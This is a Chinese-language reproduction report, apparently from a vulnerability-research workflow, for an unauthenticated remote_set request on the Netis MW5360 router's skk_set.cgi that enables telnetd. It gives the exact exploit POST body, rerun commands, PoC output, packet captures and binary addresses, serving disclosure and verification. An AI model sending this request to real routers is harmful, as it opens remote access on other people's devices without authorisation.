# VULN-mw5360-84-unauth-remoteset-telnetd —— Netis MW5360 V1.0.1.7563 未授权 remote_set 修改远程访问配置并开启 telnetd（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：`/bin/netis.cgi` 的 `skk_set` → `loop_set` 的 setter 表（0x43b2a0）第 32 项
  `remote_set`（表项 0x43b520，name 0x428138 "remote_set"）的 w3 槽 0x43b52c 上有
  R_MIPS_REL32 重定位，加载期被填入 libapmib 的 `ex_remoteAccess`（libapmib 0x3d2e0 的
  字符串 `/bin/script/remoteAccess.sh`）。`loop_set` 在写完 MIB 后对
  `entry[2]==0 && entry[3]!=0` 的表项调 `shell_exec(entry[3])`，于是**未认证**的
  `POST /cgi-bin/skk_set.cgi`（带 `remote_set=1`）就会执行
  `/bin/script/remoteAccess.sh`（`/bin/script/*.sh` 均是 `/bin/script/cscripts` 的符号链接）。
  该分支 `call_remote_access`（0x4026d8）读 `remoteTelnet`（MIB oid 0x2dc，结构
  `{int port, int flags}`），`flags` 非 0 时执行 `killall telnetd` + `telnetd`
  （0x402dd0 / 0x402e00），并按 flags 下发 `iptables -A ... --dport <port> -j ACCEPT`
  等规则（0x402b94..0x402c78）。**CWE-306（Missing Authentication for Critical Function）/
  CWE-862**。
- 入口：未认证 `POST /cgi-bin/skk_set.cgi`，body
  `remote_set=1&app=remote_access&wl_link=0&remoteTelnet=23,3`
  （与前端 `web/js/remote_access.js` 的 `setData()` 完全一致：`remoteTelnet` 的值为
  "port,flags"，flags 1=LAN、2=WAN、3=两者）。全程不带 Cookie，`skk_get.cgi?...app=routerState`
  返回 `"login_flag":"0"`。
- 证据：
  - `evidence/VULN-mw5360-84-unauth-remoteset-telnetd.pcap` —— 70 帧，45352 字节，sha256
    `59fc77192def068c3a7bc1ce653d86fdf05e3f48b5f1c09f1d54d777d4069543`，本次运行 nonce
    `RV-f8a2aad112b72bd5317008bd`（PCAP 原始字节里出现 3 次：2 个 skk_get GET + 1 个 skk_set
    POST 的 `X-Repro-Nonce` 头；全段无 `Cookie:` 头）
  - `poc/vuln-mw5360-84-unauth-remoteset-telnetd.py` —— 独立可跑，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N` = **7.5 (High)**
  （只计动态证到的「未认证改远程访问策略 + 开启 telnet 服务（TCP/23 LISTEN）」的
  Integrity 影响。lab 无 legacy pty，telnet 登录后的 shell 无法验证，故不把 C/H 计入；
  若真机上 telnet 登录能拿到管理 shell（同固件默认管理员口令为空的 VULN-mw5360-12 现象），
  分值会更高。）

## 2. 前置条件与边界

- **无需认证**：PoC 从始至终不带 Cookie，`skk_get.cgi?...app=routerState` 返回
  `"login_flag":"0"`（PCAP 中亦无 `Cookie:` 头）。`skk_set.cgi` 默认 MIB 下的未授权可达性
  与 VULN-mw5360-11/34/36/43 一致。
- **无需非默认配置**：容器出厂状态 `remoteTelnet` 为 "0 0"（即 port=0, flags=0），
  同一条未认证 POST 把它写成 "23 3"。
- **字段格式**：`remoteTelnet` = mib_table oid 0x2dc，8 字节结构 `{int port, int flags}`；
  skk_set 的表单值按 "port,flags" 解析，skk_get 以 `"port flags"`（空格分隔）输出
  （实测写入 "23,3" 后读回 `"23 3"`）。
- **触发链分两段**：
  1. `skk_set` 的 `loop_set` 在写完 MIB 后执行 `shell_exec("/bin/script/remoteAccess.sh")`；
  2. `remoteAccess.sh`（cscripts `call_remote_access` 0x4026d8）读 `remoteTelnet`，
     flags 非 0 → `killall telnetd`（0x402dd0）+ `telnetd`（0x402e00）。
- **lab 的 binfmt 限制（lab 特有，必须披露）**：本镜像容器里 vendor `remoteAccess.sh`
  （cscripts 的 ELF，`e_ident[8]=1`）不能被 `/bin/sh` 直接 exec —— qemu-mipsel 的
  binfmt_misc magic 要求 `e_ident[8]=0`，netis.cgi 的 `shell_exec("/bin/script/remoteAccess.sh")`
  在本 lab 里以 exec-format 错误失败；`/bin/iptables`（MIPS ELF）同样无法在 sh 里跑。
  PoC 因此用

      docker exec <容器> /hostbin/busybox timeout 15 \
          /qemu-mipsel-static /bin/script/remoteAccess.sh

  直接跑同一个 vendor 脚本（就是 loop_set 0x419734 的 shell_exec 要跑的那一个）。
  真机上这一步由 netis.cgi 自己在该 skk_set 请求里完成。因 iptables 在 lab 里无法执行，
  iptables 规则只做了静态确认，未动态验证。
- **telnet 登录未验证**：容器缺 legacy pty（vendor telnetd 用 `/dev/ptyXX` 命名），
  telnetd 能监听但无法开 pty（与种子 CVE-2026-144285 报告相同的 lab 限制）。
- **与种子 CVE-2026-144285 的区别**：种子是隐藏 CGI `bXB0b29sZW5hYmxl.cgi` → `skk_mp`
  （0x41389c）直接 `RunSystemCmd("iptables -D INPUT ... --dport 23 ...")` / `killall telnetd` /
  `telnetd &`（隐藏功能，CWE-912；它的命令串是硬编码的）。本条走的是**文档化的远程访问配置
  接口**：`skk_set` 的 `remote_set` 表项 → cscripts `remoteAccess.sh`，写入的是 `remoteTelnet`
  配置值并按其 flags 装 iptables 规则；两者组件、sink、输入参数都不同。
- **与 VULN-mw5360-43 的区别**：43 是 `ddns_set` → `ddns.sh` 的 ddnsDaemon 命令拼接注入
  （CWE-78，命令注入）；本条无命令拼接，是缺认证的敏感功能调用（CWE-306），sink 是
  `remote_set` → `remoteAccess.sh`，参数是 `remoteTelnet`。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （镜像名按 `docker images` 自发现，tag `:1.0.1.7563`；命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563`，sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacbcef6e5729421996c2025f`；`/bin/script/cscripts`
  sha256 `db1785468dd2ac6080c9b3262340c307ce48be49f652bd7eb23dc60b7559f982`
- 容器：`docker run -itdP --name mw5360_w7d2c $IMG`，`docker port mw5360_w7d2c 80/tcp`
  → 宿主端口 56678；`/login.html` 返回 200 后开始
- 观测：容器只 `EXPOSE 80/tcp`，PoC 用
  `docker exec mw5360_w7d2c /hostbin/busybox sh -c "cat /proc/net/tcp /proc/net/tcp6; ps"`
  读容器内监听表 / 进程表（lab 观测手段，不是漏洞的一部分）

## 4. 可重跑步骤

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 全新容器（按 tag 取镜像 ID，避免写出脱敏的命名空间前缀）
IMG=$(docker images --format '{{.ID}} {{.Tag}}' | awk '$2=="1.0.1.7563"{print $1; exit}')
docker run -itdP --name mw5360_w7d2c "$IMG"
PORT=$(docker port mw5360_w7d2c 80/tcp | sed 's/.*://')
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:$PORT/login.html

# 2) 手动跑 PoC（可选）
python3 poc/vuln-mw5360-84-unauth-remoteset-telnetd.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（写 MANIFEST 即 PASS）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-84-unauth-remoteset-telnetd.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-84-unauth-remoteset-telnetd \
    --iface lo0 --capture-port $PORT --max-secs 30 --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-84-unauth-remoteset-telnetd.pcap`，70 帧，45352 字节
- sha256：`59fc77192def068c3a7bc1ce653d86fdf05e3f48b5f1c09f1d54d777d4069543`
- nonce：`RV-f8a2aad112b72bd5317008bd`，PCAP 原始字节出现 3 次（3 个请求的
  `X-Repro-Nonce` 头；全段无 `Cookie:` 头）
- 请求（`tshark -r ... -Y 'http.request' -T fields -e frame.number -e http.request.method -e http.request.uri`）：

```
frame  5  GET  /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState
frame 34  POST /cgi-bin/skk_set.cgi   body=remote_set=1&app=remote_access&wl_link=0&remoteTelnet=23%2C3
frame 47  GET  /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState
```

- 3 条 TCP 会话（127.0.0.1:50384/50395/50396 ↔ 127.0.0.1:56678），HTTP 请求/响应均在
  `X-Repro-Nonce` 头携带本次 nonce

### 5.2 PoC 输出（同代码，全新容器上的完整输出）

```
target=http://127.0.0.1:56677 nonce=-
container=mw5360_w7d2c
[PASS] baseline: no TCP/23 LISTEN and no telnetd process: listen23=False procs=0 no :0017 LISTEN
[PASS] unauthenticated: routerState login_flag=0 (no Cookie sent): HTTP 200 login_flag=0
[PASS] control: remoteAccess.sh with default remoteTelnet (0 0) starts no telnetd / no TCP/23: listen23=False procs=0
[PASS] trigger: unauth POST skk_set.cgi remote_set=1 remoteTelnet=23,3 -> SUCCESS: HTTP 200 body='["SUCCESS"]'
[PASS] MIB: skk_get routerState shows remoteTelnet '23 3': remoteTelnet='23 3'
remoteAccess.sh output tail: '.../bin/iptables: line 1: \x7fELF...: not found ...'
[PASS] trigger: remoteAccess.sh now starts telnetd and TCP/23 is LISTEN: listen23=True procs=1 first='261 nobody   {telnetd} /usr/bin/qemu-mipsel-static /usr/sbin/telnetd'
REPRO_VERDICT: PASS ...
```

（`remoteAccess.sh output tail` 里的 `/bin/iptables ... not found` 是 lab binfmt 限制导致的
iptables 调用失败，见 §2；telnetd 本身在 qemu 下启动成功。）

### 5.3 关键响应 / 产物

- `skk_set.cgi` 响应 body 为 `["SUCCESS"]`（frame 34 的响应）
- 触发后 `skk_get.cgi` 的 routerState JSON 里 `"remoteTelnet":"23 3"`（默认为 `"0 0"`），
  且 `login_flag` 仍为 `"0"` —— 证明未认证写入落在 MIB oid 0x2dc
- 容器内 `/proc/net/tcp6` 出现 `...:0017 ... 0A`（TCP/23 LISTEN），`ps` 出现
  `{telnetd} /usr/bin/qemu-mipsel-static /usr/sbin/telnetd`

### 5.4 静态依据

`/bin/netis.cgi.mips`（MIPS32-LE，基址 0x400000）：

- setter 表 0x43b2a0（20 字节表项 `{name, h1, h2, w3, w4}`）：第 32 项位于 0x43b520，
  name = 0x428138 `"remote_set"`，w3 槽 0x43b52c 上有 R_MIPS_REL32（type 3）重定位，
  符号 `ex_remoteAccess`（libapmib 导出）
- `skk_set` 0x419790 → `loop_set` 0x4193b4：遍历 setter 表；写完 MIB 后对
  `entry[2]==0 && entry[3]!=0` 的表项组 `argv={entry[3], NULL}` 调 `shell_exec`
  （0x419734 的 `jal 0x429c70`，GOT 0x43a658，符号 `shell_exec`）。同机制已在
  VULN-mw5360-43（ddns_set → ex_ddns）动态验证。
- `remoteTelnet` 字段：libapmib `mib_table` oid 0x2dc；`remote_set` 写入后由
  cscripts 读出（见下）。
- libapmib.so：字符串 0x3d2e0 `/bin/script/remoteAccess.sh`；符号 `ex_remoteAccess`
  （0x4ca3）指向它

`/bin/script/cscripts`（MIPS32-LE，基址 0x400000）：

- 脚本分发表：`remoteAccess.sh`（字符串 0x21040）→ 0x4026d8 `call_remote_access`
  （cscr 的 scripts 表项，`cscripts` 以 argv[0] 的 basename 选择分支）
- `call_remote_access` 0x4026d8：
  - 0x402b1c 读 `lbu 0x3c($fp)`（remoteTelnet 的 flags 字段）→ 0x402b88 分支生成
    `%s-i %s` 接口前缀（flags 3 无限制=LAN+WAN、2 为 `! -i br0`、1 为 `-i br0`），
    0x402bd4 `RunSystemCmd(0x42145c = "iptables -A %s %s -p tcp -m state --state NEW --dport %d -j ACCEPT")`
  - 0x402dc4 `apmib_get(0x2dc, fp+0x38)` —— remoteTelnet 结构 `{port, flags}`
  - 0x402dd0 `RunSystemCmd(0x42156c = "killall telnetd > /dev/null 2>&1")`
  - 0x402df4 `lbu 0x3c($fp)` 为 0 则跳过；非 0 时 0x402e00 调
    `RunSystemCmd(0x421590 = "telnetd")`
- 附带规则字符串：0x4214a0 `"iptables -A %s ! -i %s -p tcp --dport %d -j DROP"`、
  0x4214d4 `"iptables -t nat -A %s ! -i %s -p tcp --dport %d -j REDIRECT --to-port %d"`
- 前端依据：`web/js/remote_access.js` 的 `setData()` 提交
  `{remote_set:"1", app:"remote_access", wl_link:0, remoteTelnet:"<port>,<flags>"}`

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 容器内 `/proc/net/tcp*` + `ps` | 无 TCP/23 LISTEN、无 telnetd | 无 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 1 | 默认 remoteTelnet "0 0" 下跑 remoteAccess.sh | 不启 telnetd、无 TCP/23 | 无 |
| 触发 1 | 未认证 POST `remote_set=1&app=remote_access&wl_link=0&remoteTelnet=23,3` | `["SUCCESS"]` | `["SUCCESS"]` |
| 字段确认 | `GET skk_get.cgi?...routerState` | `remoteTelnet` == `23 3` | `23 3` |
| 触发 2 | 再跑 remoteAccess.sh | telnetd 进程 + TCP/23 LISTEN | 有（LISTEN 0A） |

判定：同时满足「基线/对照无 telnetd + 未认证 POST 写入 remoteTelnet=23 3 + 跑脚本后
telnetd 进程与 TCP/23 LISTEN 出现 + PCAP 含本次 nonce」→ PASS（repro-verify 严格判读，exit 0）。

## 7. 没测 / 未成功的部分（如实边界）

- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机上
  `shell_exec("/bin/script/remoteAccess.sh")` 由同一次 skk_set 请求触发（lab 里因 binfmt
  限制由 PoC 用 qemu 代跑，见 §2）。
- **iptables 规则未动态验证**：lab 里 `/bin/iptables` 是 MIPS ELF，sh 里跑不起来；
  `iptables -A ... --dport 23 -j ACCEPT` / DROP / REDIRECT 规则只做了静态确认。
- **telnet 登录未测**：容器缺 legacy pty，telnetd 无法开 pty；telnet 登录后是否拿到
  shell / 是否需要口令未验证（因此 CVSS 未计 C:H/I:H）。
- **remoteHTTP / remoteSSH / remotePING / remoteTR069 等同一 setter 的其它字段**：同一
  `remote_set` 表项、同一 flags 机制，未单列/未逐一动态验证（telnet 是唯一会新起服务的）。
- **未测 WAN 侧可达性**：容器无外部 WAN 接口；flags=3 的 `-i` 语义来自静态代码。
- **未测 MIB 持久化**（apmib 保存到 flash）对重启后行为的影响。
- **未测认证态**请求（带 session）与 skk_set 其它表项。

## 8. 参考

- 同固件相关交付：`REPORT-CVE-2026-144285.md`（种子，隐藏 CGI 直接起 telnetd）、
  `REPORT-VULN-mw5360-11-unauth-passwd-change.md`（同 skk_set 未授权入口）、
  `REPORT-VULN-mw5360-43-cmdinj-ddns-domainname.md`（同 loop_set → shell_exec 机制）
- 静态工具：`agents/cscr2/`（capstone 脚本：dump_tables.py、csd.py、netis_relocs.py、
  mibtable.py、dump_setter.py）；`agents/wave7a/setfunc.txt`（setter 表解析结果）
